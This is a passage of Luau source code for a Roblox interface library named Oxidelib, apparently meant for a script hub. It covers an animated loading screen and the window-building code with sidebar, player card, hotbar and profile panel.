			BackgroundTransparency = 1,
			ZIndex = 502,
			Parent = content,
		})
		local motion = make("UIScale", { Parent = stage })

		local cardH = math.floor(400 * math.clamp(windowSize.Y.Offset / math.max(1, windowSize.X.Offset), 0.4, 1) + 0.5)
		local cardWrap = make("Frame", {
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromOffset(310, 18 + cardH / 2),
			Size = UDim2.fromOffset(400, cardH),
			BackgroundTransparency = 1,
			Visible = false,
			ZIndex = 503,
			Parent = stage,
		})
		local cardScale = make("UIScale", { Scale = 0.82, Parent = cardWrap })
		local rings = {}
		for i, ring in ipairs({ { 2, 0.1 }, { 5, 0.62 }, { 10, 0.8 }, { 17, 0.89 }, { 26, 0.95 } }) do
			local holder = make("Frame", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, ZIndex = 503, Parent = cardWrap })
			corner(holder, 14)
			rings[i] = {
				stroke = make("UIStroke", { Thickness = ring[1], Transparency = 1, ApplyStrokeMode = Enum.ApplyStrokeMode.Border, Parent = holder }),
				strength = 1 - ring[2],
			}
		end
		local card = make("CanvasGroup", { Size = UDim2.fromScale(1, 1), BackgroundColor3 = black, GroupTransparency = 1, ZIndex = 504, Parent = cardWrap })
		corner(card, 14)
		local shade = make("Frame", { Size = UDim2.fromScale(1, 1), BackgroundColor3 = black, ZIndex = 3, Parent = card })
		make("UIGradient", {
			Rotation = 90,
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 1),
				NumberSequenceKeypoint.new(0.55, 0.9),
				NumberSequenceKeypoint.new(1, 0.4),
			}),
			Parent = shade,
		})
		local sheen = make("Frame", { Size = UDim2.fromScale(1, 1), BackgroundColor3 = white, ZIndex = 4, Parent = card })
		local sheenGrad = make("UIGradient", {
			Rotation = 25,
			Offset = Vector2.new(-1, 0),
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 1),
				NumberSequenceKeypoint.new(0.4, 1),
				NumberSequenceKeypoint.new(0.5, 0.55),
				NumberSequenceKeypoint.new(0.6, 1),
				NumberSequenceKeypoint.new(1, 1),
			}),
			Parent = sheen,
		})
		local edgeHolder = make("Frame", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, ZIndex = 505, Parent = cardWrap })
		corner(edgeHolder, 14)
		local edge = make("UIStroke", { Color = white, Thickness = 1.5, Transparency = 1, ApplyStrokeMode = Enum.ApplyStrokeMode.Border, Parent = edgeHolder })
		local edgeGrad = make("UIGradient", { Parent = edge })

		local function label(props)
			props.AnchorPoint = Vector2.new(0.5, 0.5)
			props.BackgroundTransparency = 1
			props.TextTransparency = 1
			props.TextXAlignment = Enum.TextXAlignment.Center
			props.ZIndex = 506
			props.Parent = stage
			return make("TextLabel", props)
		end
		local title = label({
			Position = UDim2.fromOffset(310, 340),
			Size = UDim2.fromOffset(600, 50),
			Text = tostring(opts.LoadingText or opts.Name or "Oxidelib"),
			Font = Enum.Font.GothamBlack,
			TextScaled = true,
			TextColor3 = white,
			TextStrokeColor3 = black,
			TextStrokeTransparency = 1,
		})
		make("UITextSizeConstraint", { MaxTextSize = 44, Parent = title })
		local titleScale = make("UIScale", { Scale = 1.7, Parent = title })
		local titleGrad = make("UIGradient", { Parent = title })
		local subText = tostring(opts.LoadingSubtitle or "HUB")
		pcall(function()
			local letters = {}
			for _, code in utf8.codes(string.upper(subText)) do
				table.insert(letters, utf8.char(code))
			end
			subText = table.concat(letters, " ")
		end)
		local sub = label({
			Position = UDim2.fromOffset(310, 381),
			Size = UDim2.fromOffset(600, 18),
			Text = subText,
			Font = Enum.Font.GothamBold,
			TextSize = 13,
			TextColor3 = white,
		})
		local track = make("Frame", {
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromOffset(310, 410),
			Size = UDim2.fromOffset(240, 4),
			BackgroundColor3 = white,
			BackgroundTransparency = 1,
			ZIndex = 506,
			Parent = stage,
		})
		circle(track)
		local fill = make("Frame", { Size = UDim2.fromScale(0, 1), BackgroundColor3 = white, ZIndex = 507, Parent = track })
		circle(fill)
		local fillGrad = make("UIGradient", { Parent = fill })
		local head = make("Frame", {
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(1, 0.5),
			Size = UDim2.fromOffset(8, 8),
			BackgroundColor3 = white,
			BackgroundTransparency = 1,
			ZIndex = 508,
			Parent = fill,
		})
		circle(head)
		local headGlow = make("UIStroke", { Color = white, Thickness = 4, Transparency = 1, Parent = head })
		local footer = label({
			Position = UDim2.fromOffset(310, 434),
			Size = UDim2.fromOffset(600, 14),
			Text = tostring(opts.LoadingFooter or "Oxidelib"),
			Font = Enum.Font.GothamMedium,
			TextSize = 11,
			TextColor3 = white,
		})
		untag(layer)
		for _, d in ipairs(layer:GetDescendants()) do
			untag(d)
		end

		local function tint(acc)
			local light = acc:Lerp(white, 0.3)
			local deep = acc:Lerp(black, 0.5)
			wash.BackgroundColor3 = acc
			rings[1].stroke.Color = acc:Lerp(white, 0.35)
			for i = 2, #rings do
				rings[i].stroke.Color = acc
			end
			edgeGrad.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, acc),
				ColorSequenceKeypoint.new(0.44, acc),
				ColorSequenceKeypoint.new(0.5, white),
				ColorSequenceKeypoint.new(0.56, acc),
				ColorSequenceKeypoint.new(1, acc),
			})
			titleGrad.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, light),
				ColorSequenceKeypoint.new(0.42, light),
				ColorSequenceKeypoint.new(0.5, white),
				ColorSequenceKeypoint.new(0.58, light),
				ColorSequenceKeypoint.new(1, light),
			})
			title.TextStrokeColor3 = deep
			sub.TextColor3 = acc:Lerp(white, 0.65)
			footer.TextColor3 = acc:Lerp(white, 0.5)
			fillGrad.Color = ColorSequence.new(deep:Lerp(acc, 0.4), light)
			headGlow.Color = acc
		end

		local labels, delays, speed, playing, glowOn = {}, nil, 1, false, false
		local t, glow, frame, clock = 0, 0, 1, 0
		local conn
		conn = RunService.RenderStepped:Connect(function(dt)
			if not layer.Parent then
				conn:Disconnect()
				return
			end
			t += dt
			titleGrad.Offset = Vector2.new((t * 0.7) % 3 - 1, 0)
			edgeGrad.Rotation = (t * 110) % 360
			glow += ((glowOn and 1 or 0) - glow) * math.min(1, dt * 5)
			local breathe = 0.82 + 0.18 * math.sin(t * 2.6)
			for i, ring in ipairs(rings) do
				ring.stroke.Transparency = 1 - ring.strength * glow * (i == 1 and 1 or breathe)
			end
			edge.Transparency = 1 - glow
			local n = #labels
			if not (playing and n > 1) then
				return
			end
			clock += dt * 1000 * speed
			local cur, guard = frame, 0
			while clock >= (delays[cur] or 100) and guard < n do
				clock -= (delays[cur] or 100)
				cur = cur % n + 1
				guard += 1
			end
			if guard >= n then
				clock = 0
			end
			if cur ~= frame then
				labels[frame].Visible = false
				labels[cur].Visible = true
				frame = cur
			end
		end)

		local function run()
			if L.blur then
				TweenService:Create(L.blur, TweenInfo.new(0.4, Enum.EasingStyle.Quad), { Size = 12 }):Play()
			end
			if L.sound then
				pcall(function()
					L.sound:Play()
				end)
				TweenService:Create(L.sound, TweenInfo.new(0.5), { Volume = math.clamp(tonumber(opts.LoadingSoundVolume) or 0.45, 0, 1) }):Play()
			end
			TweenService:Create(layer, TweenInfo.new(0.34, Enum.EasingStyle.Quad), { BackgroundTransparency = overlay }):Play()
			local stop = os.clock() + 0.9
			while shot == nil and os.clock() < stop do
				task.wait()
			end
			if not layer.Parent then
				return
			end
			local pic = shot or nil
			tint((pic and BG.toColor(pic.accent)) or C.Accent)
			TweenService:Create(wash, TweenInfo.new(0.8, Enum.EasingStyle.Quad), { BackgroundTransparency = 0 }):Play()
			if pic then
				delays, speed = pic.delays or {}, pic.speed or 1
				for i, id in ipairs(pic.ids) do
					local img = make("ImageLabel", {
						Image = id,
						ScaleType = BG.SCALES[pic.scale] or Enum.ScaleType.Crop,
						BackgroundTransparency = 1,
						Size = UDim2.fromScale(1, 1),
						Visible = i == 1,
						ZIndex = 1,
						Parent = card,
					})
					untag(img)
					labels[i] = img
				end
				local function alive()
					return layer.Parent ~= nil
				end
				BG.preload({ labels[1] }, 1.5, alive)
				if not layer.Parent then
					return
				end
				if #labels > 1 then
					task.spawn(function()
						BG.preload(labels, 10, alive)
						playing = true
					end)
				end
				cardWrap.Visible = true
				glowOn = true
				TweenService:Create(cardScale, TweenInfo.new(0.55, Enum.EasingStyle.Back, Enum.EasingDirection.Out), { Scale = 1 }):Play()
				TweenService:Create(card, TweenInfo.new(0.3, Enum.EasingStyle.Quad), { GroupTransparency = 0 }):Play()
				task.delay(0.2, function()
					if sheen.Parent then
						TweenService:Create(sheenGrad, TweenInfo.new(0.9, Enum.EasingStyle.Quad, Enum.EasingDirection.InOut), { Offset = Vector2.new(1, 0) }):Play()
					end
				end)
				task.wait(0.35)
			else
				for _, item in ipairs({ title, sub, track, footer }) do
					item.Position = item.Position + UDim2.fromOffset(0, -150)
				end
			end
			if not layer.Parent then
				return
			end
			TweenService:Create(title, TweenInfo.new(0.14, Enum.EasingStyle.Quad), { TextTransparency = 0, TextStrokeTransparency = 0.55 }):Play()
			TweenService:Create(titleScale, TweenInfo.new(0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out), { Scale = 1 }):Play()
			task.delay(0.15, function()
				if not layer.Parent then
					return
				end
				local hit = TweenService:Create(motion, TweenInfo.new(0.07, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), { Scale = 1.025 })
				hit:Play()
				hit.Completed:Wait()
				if L.finishing then
					return
				end
				TweenService:Create(motion, TweenInfo.new(0.3, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), { Scale = 1 }):Play()
			end)
			task.wait(0.22)
			TweenService:Create(sub, TweenInfo.new(0.35, Enum.EasingStyle.Quad), { TextTransparency = 0.1 }):Play()
			TweenService:Create(track, TweenInfo.new(0.35, Enum.EasingStyle.Quad), { BackgroundTransparency = 0.88 }):Play()
			TweenService:Create(head, TweenInfo.new(0.35, Enum.EasingStyle.Quad), { BackgroundTransparency = 0 }):Play()
			TweenService:Create(headGlow, TweenInfo.new(0.35, Enum.EasingStyle.Quad), { Transparency = 0.55 }):Play()
			task.wait(0.12)
			TweenService:Create(footer, TweenInfo.new(0.35, Enum.EasingStyle.Quad), { TextTransparency = 0.35 }):Play()
			local rest = math.max(0.5, duration - (os.clock() - started))
			TweenService:Create(fill, TweenInfo.new(rest, Enum.EasingStyle.Quad, Enum.EasingDirection.InOut), { Size = UDim2.fromScale(1, 1) }):Play()
			task.wait(rest)
		end
		task.spawn(function()
			local ok, err = pcall(run)
			if not ok then
				warn("[Oxidelib] loading screen: " .. tostring(err))
			end
			L.motionDone = true
		end)

		function L.finish()
			L.finishing = true
			local info = TweenInfo.new(0.5, Enum.EasingStyle.Quart, Enum.EasingDirection.InOut)
			local fade = TweenService:Create(layer, info, { GroupTransparency = 1 })
			fade:Play()
			TweenService:Create(motion, TweenInfo.new(0.5, Enum.EasingStyle.Quart, Enum.EasingDirection.In), { Scale = 1.12 }):Play()
			if L.blur then
				TweenService:Create(L.blur, info, { Size = 0 }):Play()
			end
			if L.sound then
				TweenService:Create(L.sound, TweenInfo.new(0.5), { Volume = 0 }):Play()
			end
			fade.Completed:Wait()
			L.gone = true
			conn:Disconnect()
			if layer.Parent then
				layer:Destroy()
			end
			pcall(function()
				if L.blur then
					L.blur:Destroy()
				end
			end)
			pcall(function()
				if L.sound then
					L.sound:Stop()
					L.sound:Destroy()
				end
			end)
			task.delay(8, function()
				if BG.previewAccent then
					BG.previewAccent = nil
					BG.syncAccent()
				end
			end)
		end
		return L
	end

	function Library:CreateWindow(opts)
		opts = opts or {}

		local logoAsset = normalizeAssetId(opts.Logo or "rbxassetid://114345069590059")
		local windowSize = opts.Size or UDim2.fromOffset(700, 490)
		local windowPosition = opts.Position or UDim2.fromScale(0.5, 0.5)
		local guiName = opts.GuiName or "Oxidelib"

		local isMobile = (opts.Mobile == true) or (opts.Mobile ~= false and UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled)

		local targetParent
		if typeof(opts.Parent) == "Instance" then
			targetParent = opts.Parent
		else
			pcall(function()
				targetParent = (gethui and gethui()) or game:GetService("CoreGui")
			end)
			if not targetParent then
				targetParent = Players.LocalPlayer:WaitForChild("PlayerGui")
			end
		end

		local function removeExistingGui(parent)
			if opts.ReplaceExisting == false or not parent then
				return
			end
			for _, child in ipairs(parent:GetChildren()) do
				if child:IsA("ScreenGui") and child.Name == guiName then
					child:Destroy()
				end
			end
		end

		removeExistingGui(targetParent)

		local screenGui = make("ScreenGui", {
			Name = guiName,
			ResetOnSpawn = false,
			IgnoreGuiInset = true,
			ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
			DisplayOrder = opts.DisplayOrder or 10,
		})
		if not pcall(function()
			screenGui.Parent = targetParent
		end) then
			targetParent = Players.LocalPlayer:WaitForChild("PlayerGui")
			removeExistingGui(targetParent)
			screenGui.Parent = targetParent
		end
		table.insert(Library._windows, screenGui)

		local containerW = windowSize.X.Offset
		local containerH = windowSize.Y.Offset + 8 + 36

		local container = make("Frame", {
			Name = "OxidelibContainer",
			Size = UDim2.fromOffset(containerW, containerH),
			Position = windowPosition,
			AnchorPoint = Vector2.new(0.5, 0.5),
			BackgroundTransparency = 1,
			ZIndex = 2,
			Parent = screenGui,
		})
		local containerScale = make("UIScale", { Scale = 1, Parent = container })

		local loadingEnabled = opts.LoadingAnimation ~= false
		local loadingComplete = not loadingEnabled
		local loader = loadingEnabled and buildLoadingScreen(screenGui, opts, windowSize) or nil

		local main = make("Frame", {
			Name = "Main",
			Size = windowSize,
			Position = UDim2.fromOffset(0, 0),
			BackgroundColor3 = C.WindowBg,
			ClipsDescendants = true,
			Visible = not loadingEnabled,
			ZIndex = 2,
			Parent = container,
		})
		corner(main, 12)
		stroke(main, C.Border)

		local mainGlowStroke = make("UIStroke", {
			Color = C.Accent,
			Thickness = 1.6,
			ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
			Transparency = 0,
			Parent = main,
		})
		local mainGlowGradient = make("UIGradient", {
			Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0.00, C.Accent),
				ColorSequenceKeypoint.new(0.42, C.Accent),
				ColorSequenceKeypoint.new(0.50, Color3.fromRGB(255, 255, 255)),
				ColorSequenceKeypoint.new(0.58, C.Accent),
				ColorSequenceKeypoint.new(1.00, C.Accent),
			}),
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0.00, 1.0),
				NumberSequenceKeypoint.new(0.36, 1.0),
				NumberSequenceKeypoint.new(0.50, 0.0),
				NumberSequenceKeypoint.new(0.64, 1.0),
				NumberSequenceKeypoint.new(1.00, 1.0),
			}),
			Parent = mainGlowStroke,
		})
		mainGlowGradient:SetAttribute("ThemeGradient_Edge", "Accent")
		local mainRevealScale = make("UIScale", { Scale = loadingEnabled and 0.965 or 1, Parent = main })
		local brandShimmerGradient
		local glowT = 0
		local glowConn
		glowConn = RunService.RenderStepped:Connect(function(dt)
			if not main or not main.Parent then
				if glowConn then
					glowConn:Disconnect()
					glowConn = nil
				end
				return
			end
			glowT = (glowT + dt * 0.35) % 1
			local offset = Vector2.new(glowT * 2 - 1, 0)
			mainGlowGradient.Offset = offset
			if brandShimmerGradient then
				brandShimmerGradient.Offset = offset
			end
		end)

		local hotbar = make("Frame", {
			Name = "TabHotbar",
			AnchorPoint = Vector2.new(0.5, 0),
			Position = UDim2.new(0.5, 0, 0, windowSize.Y.Offset + 8),
			Size = UDim2.fromOffset(0, 36),
			AutomaticSize = Enum.AutomaticSize.X,
			BackgroundColor3 = C.HotbarBg,
			ClipsDescendants = false,
			Visible = not loadingEnabled,
			ZIndex = 3,
			Parent = container,
		})
		corner(hotbar, 11)
		local hotbarStroke = make("UIStroke", {
			Color = Color3.fromRGB(255, 255, 255),
			Thickness = 1,
			ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
			Parent = hotbar,
		})
		hotbarStroke:SetAttribute("Theme_Color", nil)
		edgeAccentGradient(hotbarStroke, "Accent", "HotbarBorder", 0.15)
		pad(hotbar, 5, 5, 10, 10)

		local hotbarInner = make("Frame", {
			Name = "HotbarInner",
			Size = UDim2.new(0, 0, 1, 0),
			AutomaticSize = Enum.AutomaticSize.X,
			BackgroundTransparency = 1,
			ZIndex = 4,
			Parent = hotbar,
		})
		make("UIListLayout", {
			FillDirection = Enum.FillDirection.Horizontal,
			VerticalAlignment = Enum.VerticalAlignment.Center,
			HorizontalAlignment = Enum.HorizontalAlignment.Center,
			SortOrder = Enum.SortOrder.LayoutOrder,
			Padding = UDim.new(0, 4),
			Parent = hotbarInner,
		})

		local minimized = false
		local mainTopButtons = {}
		local burgerButton
		local windowRef
		local noDrag = {}
		table.insert(noDrag, hotbar)

		local function setMinimized(o)
			minimized = o == true
			for _, b in ipairs(mainTopButtons) do
				if b and b.Parent then
					b.Visible = not minimized
				end
			end
			if burgerButton and burgerButton.Parent then
				burgerButton.Visible = minimized
			end
			main.Visible = not minimized
			hotbar.Visible = not minimized
			if windowRef then
				windowRef._minimized = minimized
			end
		end

		local controls, minimizeBtn, closeBtn = windowControls(main, 10, UDim2.new(1, -10, 0, 10))
		table.insert(mainTopButtons, closeBtn)
		table.insert(mainTopButtons, minimizeBtn)
		table.insert(noDrag, controls)
		table.insert(noDrag, closeBtn)
		table.insert(noDrag, minimizeBtn)

		burgerButton = make("TextButton", {
			Text = "",
			Font = Enum.Font.GothamBold,
			TextSize = 13,
			TextColor3 = C.White,
			AnchorPoint = Vector2.new(1, 0),
			Position = UDim2.new(1, -12, 0, 12),
			Size = UDim2.fromOffset(34, 18),
			BackgroundColor3 = C.CardBg,
			Visible = false,
			ZIndex = 11,
			Parent = screenGui,
		})
		corner(burgerButton, 10)
		stroke(burgerButton, C.Border)
		local bih = make("Frame", { BackgroundTransparency = 1, Position = UDim2.fromOffset(6, 0), Size = UDim2.fromOffset(18, 18), Parent = burgerButton, ZIndex = 12 })
		make("Frame", { BackgroundColor3 = C.White, Size = UDim2.fromOffset(12, 2), Position = UDim2.fromOffset(3, 4), Parent = bih, ZIndex = 13 })
		make("Frame", { BackgroundColor3 = C.White, Size = UDim2.fromOffset(12, 2), Position = UDim2.fromOffset(3, 8), Parent = bih, ZIndex = 13 })
		make("Frame", { BackgroundColor3 = C.White, Size = UDim2.fromOffset(12, 2), Position = UDim2.fromOffset(3, 12), Parent = bih, ZIndex = 13 })
		make("ImageLabel", {
			Name = "BurgerLogo",
			Image = logoAsset,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(26, 5),
			Size = UDim2.fromOffset(8, 8),
			ZIndex = 14,
			ScaleType = Enum.ScaleType.Fit,
			Parent = burgerButton,
		})

		burgerButton.MouseButton1Click:Connect(function()
			setMinimized(false)
		end)
		closeBtn.MouseButton1Click:Connect(function()
			if windowRef and windowRef.Destroy then
				windowRef:Destroy()
			else
				if screenGui then
					screenGui:Destroy()
				end
			end
		end)
		minimizeBtn.MouseButton1Click:Connect(function()
			setMinimized(true)
		end)
		local onDragStart, onDragEnd
		local dragConn = makeDraggable(container, noDrag, function()
			if onDragStart then
				onDragStart()
			end
		end, function()
			if onDragEnd then
				onDragEnd()
			end
		end)

		local sidebar = make("Frame", { Size = UDim2.new(0, 190, 1, 0), BackgroundTransparency = 1, Parent = main })
		local brand = make("Frame", { Name = "Brand", Position = UDim2.fromOffset(12, 12), Size = UDim2.new(1, -24, 0, 64), BackgroundColor3 = C.White, Parent = sidebar })
		corner(brand, 10)
		stroke(brand, C.Border)
		brand:SetAttribute("Theme_BackgroundColor3", nil)
		local brandGrad = make("UIGradient", { Rotation = 90, Parent = brand })
		brandGrad:SetAttribute("ThemeGradient_Top", "CardBg")
		brandGrad:SetAttribute("ThemeGradient_Bottom", "Accent")
		brandGrad:SetAttribute("ThemeGradient_Strength", 0.5)
		refreshVerticalFade(brandGrad)
		local brandShimmer = make("Frame", {
			Name = "Shimmer",
			Size = UDim2.fromScale(1, 1),
			ZIndex = 0,
			BackgroundColor3 = Color3.fromRGB(210, 225, 255),
			Parent = brand,
		})
		corner(brandShimmer, 10)
		brandShimmerGradient = make("UIGradient", {
			Rotation = 45,
			Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0.00, C.Accent),
				ColorSequenceKeypoint.new(0.42, C.Accent),
				ColorSequenceKeypoint.new(0.50, Color3.fromRGB(255, 255, 255)),
				ColorSequenceKeypoint.new(0.58, C.Accent),
				ColorSequenceKeypoint.new(1.00, C.Accent),
			}),
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0.00, 1.0),
				NumberSequenceKeypoint.new(0.38, 1.0),
				NumberSequenceKeypoint.new(0.50, 0.55),
				NumberSequenceKeypoint.new(0.62, 1.0),
				NumberSequenceKeypoint.new(1.00, 1.0),
			}),
			Parent = brandShimmer,
		})
		brandShimmerGradient:SetAttribute("ThemeGradient_Edge", "Accent")
		make("TextLabel", {
			Text = opts.Name or "Oxidelib",
			Font = Enum.Font.GothamBold,
			TextSize = 13,
			TextColor3 = C.White,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(14, 16),
			Size = UDim2.new(1, -28, 0, 17),
			Parent = brand,
		})
		make("TextLabel", {
			Text = opts.BrandSubtitle or ("Oxidelib v" .. Library.Version),
			Font = Enum.Font.GothamMedium,
			TextSize = 9,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(14, 35),
			Size = UDim2.new(1, -28, 0, 13),
			Parent = brand,
		})

		local lp = Players.LocalPlayer
		local pcard = make("Frame", { Name = "PlayerCard", Position = UDim2.fromOffset(12, 88), Size = UDim2.new(1, -24, 0, 52), BackgroundColor3 = C.CardBg, Parent = sidebar })
		corner(pcard, 10)
		stroke(pcard, C.Border)
		local avH = make("Frame", { Position = UDim2.fromOffset(8, 8), Size = UDim2.fromOffset(36, 36), BackgroundColor3 = C.Element, Parent = pcard })
		corner(avH, 8)
		corner(make(
			"ImageLabel",
			{
				Image = "rbxthumb://type=AvatarHeadShot&id=" .. lp.UserId .. "&w=150&h=150",
				BackgroundTransparency = 1,
				Size = UDim2.fromScale(1, 1),
				ScaleType = Enum.ScaleType.Crop,
				Parent = avH,
			}
		), 8)
		stroke(avH, C.Accent).Transparency = 0.4
		make("TextLabel", {
			Text = lp.DisplayName,
			Font = Enum.Font.GothamBold,
			TextSize = 12,
			TextColor3 = C.White,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(52, 10),
			Size = UDim2.new(1, -60, 0, 15),
			Parent = pcard,
		})
		make("TextLabel", {
			Text = "@" .. lp.Name,
			Font = Enum.Font.Gotham,
			TextSize = 10,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(52, 28),
			Size = UDim2.new(1, -60, 0, 13),
			Parent = pcard,
		})

		local statusPlate = make(
			"Frame",
			{
				Name = "StatusPlate",
				Position = UDim2.new(0, 10, 1, -32),
				Size = UDim2.new(1, -20, 0, 26),
				BackgroundColor3 = C.CardBg,
				Visible = false,
				ZIndex = 0,
				Parent = sidebar,
			}
		)
		corner(statusPlate, 8)
		stroke(statusPlate)
		statusPlate:SetAttribute("OxidelibPlate", true)
		circle(
			(
				make(
					"Frame",
					{
						AnchorPoint = Vector2.new(0, 0.5),
						Position = UDim2.new(0, 16, 1, -19),
						Size = UDim2.fromOffset(6, 6),
						BackgroundColor3 = NOTIFICATION_STYLES.success.Color,
						Parent = sidebar,
					}
				)
			)
		)
		make("TextLabel", {
			Text = opts.StatusText or "Oxidelib is ready",
			Font = Enum.Font.GothamMedium,
			TextSize = 10,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.new(0, 28, 1, -27),
			Size = UDim2.new(1, -40, 0, 16),
			Parent = sidebar,
		})
		local divLine = make("Frame", { Position = UDim2.fromOffset(190, 0), Size = UDim2.new(0, 1, 1, 0), BackgroundColor3 = C.Accent, Parent = main })
		make(
			"UIGradient",
			{
				Rotation = 90,
				Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 1), NumberSequenceKeypoint.new(0.5, 0.5), NumberSequenceKeypoint.new(1, 1) }),
				Parent = divLine,
			}
		)
		local content = make("Frame", { Position = UDim2.fromOffset(191, 0), Size = UDim2.new(1, -191, 1, 0), BackgroundTransparency = 1, Parent = main })

		local DRAG_FADE_TWEEN = TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
		local fadeRoots = { controls, sidebar, divLine, content }
		local fadeOrig = {}
		local innerHidden = false
		local FADE_PROPS = {
			{
				prop = "BackgroundTransparency",
				test = function(d)
					return d:IsA("GuiObject")
				end,
			},
			{
				prop = "TextTransparency",
				test = function(d)
					return d:IsA("TextLabel") or d:IsA("TextButton") or d:IsA("TextBox")
				end,
			},
			{
				prop = "ImageTransparency",
				test = function(d)
					return d:IsA("ImageLabel") or d:IsA("ImageButton")
				end,
			},
			{
				prop = "ScrollBarImageTransparency",
				test = function(d)
					return d:IsA("ScrollingFrame")
				end,
			},
			{
				prop = "Transparency",
				test = function(d)
					return d:IsA("UIStroke")
				end,
			},
		}
		local function eachFadeInst(fn)
			for _, root in ipairs(fadeRoots) do
				if not (root and root.Parent) then
					continue
				end
				fn(root)
				for _, d in ipairs(root:GetDescendants()) do
					fn(d)
				end
			end
		end
		local function setInnerHidden(hide)
			if hide == innerHidden then
				return
			end
			innerHidden = hide
			eachFadeInst(function(d)
				for _, entry in ipairs(FADE_PROPS) do
					if not entry.test(d) then
						continue
					end
					local prop = entry.prop
					if hide then
						local cur = d[prop]
						if cur < 1 then
							fadeOrig[d] = fadeOrig[d] or {}
							if fadeOrig[d][prop] == nil then
								fadeOrig[d][prop] = cur
							end
							TweenService:Create(d, DRAG_FADE_TWEEN, { [prop] = 1 }):Play()
						end
					else
						local o = fadeOrig[d]
						if o and o[prop] ~= nil then
							TweenService:Create(d, DRAG_FADE_TWEEN, { [prop] = o[prop] }):Play()
						end
					end
				end
			end)
		end
		onDragStart = function()
			setInnerHidden(true)
		end
		onDragEnd = function()
			setInnerHidden(false)
		end

		local notificationHolder = make("Frame", {
			Name = "Notifications",
			AnchorPoint = Vector2.new(1, 0),
			Position = UDim2.new(1, -16, 0, 16),
			Size = UDim2.new(0, 300, 1, -32),
			BackgroundTransparency = 1,
			ZIndex = 200,
			Parent = screenGui,
		})
		make("UIListLayout", {
			FillDirection = Enum.FillDirection.Vertical,
			HorizontalAlignment = Enum.HorizontalAlignment.Right,
			SortOrder = Enum.SortOrder.LayoutOrder,
			Padding = UDim.new(0, 6),
			Parent = notificationHolder,
		})

		local localPlayer = Players.LocalPlayer
		local profileKey = typeof(opts.ProfileKey) == "EnumItem" and opts.ProfileKey or Enum.KeyCode.K
		local toggleKey = (opts.ToggleKey == false) and nil or (typeof(opts.ToggleKey) == "EnumItem" and opts.ToggleKey or Enum.KeyCode.RightShift)
		local profileWidth = math.max(280, tonumber(opts.ProfileWidth) or 312)
		local bottomMargin = math.max(10, tonumber(opts.ProfileBottomMargin) or 18)
		local profileOpenPos = UDim2.new(1, -18, 1, -bottomMargin)
		local profileClosedPos = UDim2.new(1, profileWidth + 28, 1, -bottomMargin)
		local profileOpen = false

		local toggleMusic
		local closeMusic
		local musicConns = {}

		local profilePanel = make("CanvasGroup", {
			Name = "UserProfile",
			AnchorPoint = Vector2.new(1, 1),
			Position = profileClosedPos,
			Size = UDim2.fromOffset(profileWidth, 382),
			BackgroundColor3 = C.CardBg,
			GroupTransparency = 1,
			ClipsDescendants = true,
			ZIndex = 150,
			Parent = screenGui,
		})
		corner(profilePanel, 14)
		local profileHeader = make("Frame", { Position = UDim2.fromOffset(0, 0), Size = UDim2.new(1, 0, 0, 65), BackgroundTransparency = 1, ZIndex = 151, Parent = profilePanel })
		make("TextLabel", {
			Text = opts.ProfileTitle or "PLAYER PROFILE",
			Font = Enum.Font.GothamBold,
			TextSize = 13,
			TextColor3 = C.White,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(18, 13),
			Size = UDim2.new(1, -36, 0, 18),
			ZIndex = 152,
			Parent = profileHeader,
		})
		make("TextLabel", {
			Text = "Live session overview",
			Font = Enum.Font.Gotham,
			TextSize = 10,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(18, 34),
			Size = UDim2.new(1, -36, 0, 15),
			ZIndex = 152,
			Parent = profileHeader,
		})
		make("Frame", { Position = UDim2.new(0, 18, 1, -1), Size = UDim2.new(1, -36, 0, 1), BackgroundColor3 = C.Border, ZIndex = 151, Parent = profileHeader })
		local musicToggleBtn = make("TextButton", {
			Name = "MusicToggle",
			Text = "",
			AutoButtonColor = false,
			AnchorPoint = Vector2.new(1, 0),
			Position = UDim2.new(1, -16, 0, 14),
			Size = UDim2.fromOffset(34, 34),
			BackgroundColor3 = C.Element,
			ZIndex = 153,
			Parent = profileHeader,
		})
		corner(musicToggleBtn, 9)
		stroke(musicToggleBtn, C.Border)
		local musicToggleIcon = make("ImageLabel", {
			Image = ICONS.music,
			BackgroundTransparency = 1,
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5),
